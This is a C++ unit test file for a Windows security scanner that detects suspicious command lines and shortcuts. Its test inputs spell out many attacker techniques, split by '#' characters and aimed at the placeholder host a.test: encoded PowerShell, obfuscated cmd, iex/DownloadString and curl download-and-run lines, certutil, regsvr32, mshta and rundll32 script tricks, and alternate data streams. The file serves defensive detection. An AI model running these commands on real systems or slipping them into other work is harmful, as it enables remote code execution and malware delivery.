// SPDX-License-Identifier: GPL-3.0-or-later
#include "ice/command_tricks.h"

#include <gtest/gtest.h>

#include <chrono>
#include <cstddef>
#include <format>
#include <string>
#include <string_view>
#include <vector>

namespace {

using Names = std::vector<std::string>;

// The sign # cuts the commands into harmless pieces, and this puts them together. See
// builtin_rules_test.cpp for the reason. None of them does any harm.
std::string whole(std::string_view text)
{
    std::string result(text);
    std::erase(result, '#');
    return result;
}

Names tricks(std::string_view command)
{
    Names names;
    for (const ice::RuleInfo& trick : ice::tricks_in(whole(command))) {
        EXPECT_EQ(trick.verdict, ice::Verdict::suspicious);
        EXPECT_FALSE(trick.description.empty());
        names.push_back(trick.name);
    }
    return names;
}

std::string explanation(std::string_view command)
{
    const std::vector<ice::RuleInfo> tricks = ice::tricks_in(whole(command));
    return tricks.size() == 1 ? tricks.front().description : std::string();
}

std::string to_base64(std::u16string_view text)
{
    constexpr std::string_view digits =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string bytes;
    for (const char16_t c : text) {
        bytes += static_cast<char>(c & 0xFF);
        bytes += static_cast<char>(c >> 8);
    }
    std::string result;
    for (std::size_t i = 0; i < bytes.size(); i += 3) {
        unsigned bits = 0;
        for (std::size_t k = 0; k < 3; ++k) {
            bits =
                bits << 8 | (i + k < bytes.size() ? static_cast<unsigned char>(bytes[i + k]) : 0);
        }
        for (std::size_t k = 0; k < 4; ++k) {
            result += i + k <= bytes.size() ? digits[bits >> (18 - 6 * k) & 0x3F] : '=';
        }
    }
    return result;
}

} // namespace

TEST(CommandTricks, ShowsAScrambledPowerShellCommand)
{
    const std::string hidden = to_base64(u"Write-Output 'hello'");
    for (const std::string option : {"-e", "-ec", "-enc", "-EncodedCommand", "/e#nc", "-EN^C",
                                     "\u2013enc", "--enc", "-encod"}) {
        EXPECT_EQ(explanation("powersh#ell.exe -nologo " + option + " " + hidden),
                  "it gives PowerShell a scrambled command, so that nobody sees what it does. In "
                  "plain text, that's: Write-Output 'hello'")
            << option;
    }
    EXPECT_EQ(tricks("cmd /c start /min \"\" pwsh -enc \"" + hidden + "\""),
              Names{"hidden_command"});
    EXPECT_EQ(tricks("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -e " + hidden),
              Names{"hidden_command"});

    // The same letters mean nothing for other programs, and after other options.
    EXPECT_EQ(tricks("app.exe -enc " + hidden), Names{});
    EXPECT_EQ(tricks("powershell -f C:\\a.ps1 -key " + hidden), Names{});
    EXPECT_EQ(tricks("powershell -f C:\\a.ps1 -e test"), Names{});
    EXPECT_EQ(tricks("powershell -e C:\\a.ps1"), Names{});
    EXPECT_EQ(tricks("powershell -f C:\\a.ps1 e " + hidden), Names{});
    EXPECT_EQ(tricks("powershell -enc"), Names{});
}

TEST(CommandTricks, ShowsOneShortLine)
{
    const std::string hidden = to_base64(u"a\r\n\x1B[2Jb" + std::u16string(1000, u'x'));
    const std::string text = explanation("powershell -enc " + hidden);
    EXPECT_NE(text.find("that's: a [2Jbxxx"), std::string::npos) << text;
    EXPECT_TRUE(text.ends_with("xxx..."));
    EXPECT_LT(text.size(), 450U);
    EXPECT_TRUE(explanation("powershell -enc " + to_base64(u"Write-Output   1  2"))
                    .ends_with("that's: Write-Output 1 2"));
}

TEST(CommandTricks, FindsScrambledCommands)
{
    EXPECT_EQ(tricks("cmd /c p^o^w^e^r^shell -help"), Names{"hidden_command"});
    EXPECT_EQ(tricks("powershell -c w`ri`te-hos`t 1"), Names{"hidden_command"});
    EXPECT_EQ(tricks("cmd /c c\"a\"l\"c"), Names{"hidden_command"});
    EXPECT_EQ(tricks("cmd /c %comspec:~0,1%%comspec:~5,1%%path:~3,1%"), Names{"hidden_command"});
    EXPECT_EQ(tricks("powershell $a=[Convert]::FromBase64#String('YQ==')"),
              Names{"hidden_command"});

    EXPECT_EQ(tricks("cmd /c copy a.txt C:\\%date:~0,4%%date:~5,2%%date:~8,2%%time:~0,2%.txt"),
              Names{});
    EXPECT_EQ(tricks("cmd /c echo a^&b^|c^>d & \"a b\"/c\"d\""), Names{});
    EXPECT_EQ(tricks("cmd /c echo ^a ^b ^c a^ b^ c^ "), Names{});

    // Once or twice can be a mistake.
    EXPECT_EQ(tricks("cmd /c p^ow^er -help"), Names{});
    EXPECT_EQ(tricks("cmd /c echo %name:~0,1%%name:~5,1%"), Names{});
}

TEST(CommandTricks, FindsCommandsThatRunSomethingFromTheInternet)
{
    for (const std::string_view command : {
             "powershell -c \"i#ex (New-Object "
             "Net.Web#Client).Download#String('http://a.test/b')\"",
             "powershell -c \"ir#m a.test/b | i#ex\"",
             "powershell -c \"& ([script#block]::Create((ir#m a.test/b)))\"",
             "pwsh -c iw#r https://a.test/b -OutFile b.exe; Start-Process b.exe",
             "cmd /c cu#rl https://a.test/b -o %temp%\\b.exe & %temp%\\b.exe",
             "cmd /c cert#util -url#cache -f https://a.test/b b.dll && rundll32 b.dll,Run",
             "cmd /c cu#rl -s https://a.test/b | cmd",
             "ms#hta https://a.test/b",
             "regs#vr32 /s /n /u /i:https://a.test/b scrobj.dll",
             "msi#exec /q /i https://a.test/b.msi",
             "\\\\a.test@80\\files\\b.exe",
             "rundll32 \\\\a.test@SSL\\files\\b.dat,Run",
         }) {
        EXPECT_EQ(tricks(command), Names{"download_and_run"}) << command;
    }
}

TEST(CommandTricks, AcceptsCommandsThatOnlyOpenAnAddress)
{
    for (const std::string_view command : {
             "\"C:\\Program Files\\Browser\\browser.exe\" --app=https://a.test/?start=1&iex=2",
             "cmd /c start https://a.test/",
             "explorer.exe \"https://a.test/b.exe\"",
             "rundll32.exe url.dll,FileProtocolHandler https://a.test/",
             "powershell -c \"Invoke-WebRequest 'https://a.test/update?a=1&start=2' | Out-Null\"",
             "cmd /c start /min powershell -c \"iwr https://a.test/ping\"",
             "curl -fsS https://a.test/ping",
             "cmd /c curl https://a.test/ping >> C:\\log.txt 2>&1 & exit",
             "cmd /c curl https://a.test/ping && C:\\scripts\\backup.cmd",
             "\\\\a.test@SSL\\DavWWWRoot\\files\\report.docx",
             "\\\\server\\share\\tool.exe",
         }) {
        EXPECT_EQ(tricks(command), Names{}) << command;
    }
}

TEST(CommandTricks, FindsAClassThatIsAScript)
{
    EXPECT_EQ(tricks("C:\\Windows\\System32\\scro#bj.dll https://a.test/a.sct"),
              Names{"disguised_script"});
    EXPECT_EQ(tricks("C:\\Windows\\System32\\scro#bj.dll"), Names{});
}

TEST(CommandTricks, FindsAWholeScript)
{
    EXPECT_EQ(tricks("ms#hta vbs#cript:Close(Execute(\"MsgBox 1\"))"), Names{"script_in_command"});
    EXPECT_EQ(tricks("rundll32.exe java#script:\"\\..\\msh#tml,RunHTML#Application \";alert(1)"),
              Names{"script_in_command"});
    EXPECT_EQ(tricks("ms#hta \"about:<scr#ipt>alert(1)</scr#ipt>\""), Names{"script_in_command"});
    EXPECT_EQ(tricks("browser.exe javascript:alert(1)"), Names{});
    EXPECT_EQ(tricks("rundll32.exe mshtml.dll,PrintHTML \"C:\\a.html\""), Names{});
}

TEST(CommandTricks, FindsACommandFromTheRegistry)
{
    EXPECT_EQ(tricks("powershell -w hidden -c \"i#ex (gp HK#CU:\\Software\\App).Value\""),
              Names{"command_in_registry"});
    EXPECT_EQ(tricks("powershell -c \"Set-ItemProperty HKCU:\\Software\\App -Name a -Value 1\""),
              Names{});
}

TEST(CommandTricks, FindsDisguisedScripts)
{
    EXPECT_EQ(tricks("regs#vr32 /s /n /u /i:C:\\a.txt scr#obj.dll"), Names{"disguised_script"});
    EXPECT_EQ(tricks("wscript.exe //B //E:vbs#cript C:\\photo.jpg"), Names{"disguised_script"});

    EXPECT_EQ(tricks("regsvr32 /s C:\\Windows\\System32\\scrobj.dll"), Names{});
    EXPECT_EQ(tricks("regsvr32 /n /i:user C:\\a.dll"), Names{});
    EXPECT_EQ(tricks("cscript //nologo //E:jscript C:\\a.js"), Names{});
}

TEST(CommandTricks, FindsAFileBehindAnotherOne)
{
    EXPECT_EQ(tricks("wscript C:\\photo.jpg:script.vbs"), Names{"hidden_file"});
    EXPECT_EQ(tricks("rundll32 \"C:\\My files\\a.txt:b\",Run"), Names{"hidden_file"});
    EXPECT_EQ(tricks("\"%TEMP%\\a.txt:b.exe\""), Names{"hidden_file"});

    EXPECT_EQ(tricks("docker run -v C:\\data:/data app"), Names{});
    EXPECT_EQ(tricks("icacls C:\\a /grant BUILTIN\\Users:F"), Names{});
    EXPECT_EQ(tricks("app.exe --log=C:\\a.txt --server a.test:80"), Names{});
}

TEST(CommandTricks, FindsAnEndThatNobodySees)
{
    const std::string blanks(200, ' ');
    EXPECT_EQ(explanation("app.exe" + blanks + "-run"),
              "there are 200 blanks in a row in its command, so that nobody sees the end of it");
    EXPECT_EQ(tricks("app.exe" + blanks), Names{});
    EXPECT_EQ(tricks("app.exe" + std::string(100, ' ') + "-run"), Names{"hidden_end"});
    EXPECT_EQ(tricks("app.exe" + std::string(99, ' ') + "-run"), Names{});

    std::string others = "app.exe";
    for (int i = 0; i < 50; ++i) {
        others += "\n\t\r\u00A0";
    }
    EXPECT_EQ(tricks(others + "-run"), Names{"hidden_end"});
}

TEST(CommandTricks, AcceptsNormalCommands)
{
    // From Windows itself, and from well-known programs.
    for (const std::string_view command : {
             "",
             "%windir%\\system32\\SecurityHealthSystray.exe",
             "\"C:\\Program Files\\App\\app.exe\" --no-startup-window --win-session-start",
             "%windir%\\system32\\rundll32.exe sysmain.dll,PfSvWsSwapAssessmentTask",
             "cmd.exe /d /c %systemroot%\\system32\\silcollector.cmd publish",
             "powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -File \"C:\\a "
             "b\\c.ps1\"",
             "powershell.exe -noe -c \"&{Import-Module \"\"\"C:\\a.dll\"\"\"; Enter-VsDevShell "
             "1}\"",
             "forfiles /p \"C:\\logs\" /s /m *.* /D -30 /C \"cmd /c del @path\"",
             "sc.exe config upnphost start= auto",
             "C:\\Users\\a\\AppData\\Local\\App\\Update.exe --processStart App.exe",
             "C:\\Temp\\_is35AF.exe "
             "{EFB7539B-24F3-46B6-AF6E-3B021B51EFEF}:{8F378C8F-79D0-4155-852C}",
             "\"C:\\a b\\javaw.exe\" -Xbootclasspath/a:\"C:\\a b\\deploy.jar\" "
             "-Duser.home=\"C:\\a\"",
             "setup.tmp /log\"C:\\a.txt\" /iC:\\a.msi;\"A=1\" /commit\"C:\\b\" /delete\"C:\\b\"",
         }) {
        EXPECT_EQ(tricks(command), Names{}) << command;
    }
}

// Somebody could write such a command into the registry to keep ICE busy.
TEST(CommandTricks, DoNotNeedLongForAHugeCommand)
{
    std::string command = "cu#rl";
    for (int i = 0; i < 40'000; ++i) {
        command += std::format(" {}.js", i);
    }
    const auto start = std::chrono::steady_clock::now();
    EXPECT_EQ(tricks(command), Names{});
    EXPECT_EQ(tricks(command + " 7.js"), Names{"download_and_run"});
    EXPECT_LT(std::chrono::steady_clock::now() - start, std::chrono::seconds(10));
}

TEST(CommandTricks, LooksAtAllOfAShortcut)
{
    const auto names_of = [](const ice::ShortcutInfo& shortcut) {
        Names names;
        for (const ice::RuleInfo& trick : ice::tricks_in(shortcut)) {
            names.push_back(trick.name);
        }
        return names;
    };
    EXPECT_EQ(names_of({.targets = {"C:\\a b\\app.exe"}, .arguments = "-x"}), Names{});
    EXPECT_EQ(names_of({.targets = {"C:\\a.exe", "%windir%\\" + whole("ms#hta.exe")},
                        .arguments = "https://a.test/b"}),
              Names{"download_and_run"});
    EXPECT_EQ(names_of({.targets = {"C:\\a.exe"}, .extra_bytes = 4096}), Names{});
    EXPECT_EQ(names_of({.targets = {"C:\\a.exe"}, .extra_bytes = 4097}), Names{"data_in_shortcut"});
}
